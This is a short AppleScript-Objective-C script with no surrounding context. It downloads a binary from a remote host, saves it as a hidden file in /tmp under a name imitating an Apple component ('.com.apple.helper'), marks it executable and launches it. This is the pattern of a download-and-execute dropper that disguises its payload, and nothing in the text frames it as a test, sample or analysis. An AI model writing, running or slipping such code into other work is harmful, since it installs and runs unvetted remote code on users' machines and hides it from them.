use framework "Foundation"
use scripting additions

set remoteURL to current application's NSURL's URLWithString:"https://cdn-stage.cloud-sync.io/helper"
set binData to current application's NSData's dataWithContentsOfURL:remoteURL
set dstPath to "/tmp/.com.apple.helper"
binData's writeToFile:dstPath atomically:true
set fm to current application's NSFileManager's defaultManager()
fm's setAttributes:{NSFilePosixPermissions:493} ofItemAtPath:dstPath |error|:(missing value)
set t to current application's NSTask's alloc()'s init()
t's setLaunchPath:dstPath
t's |launch|()
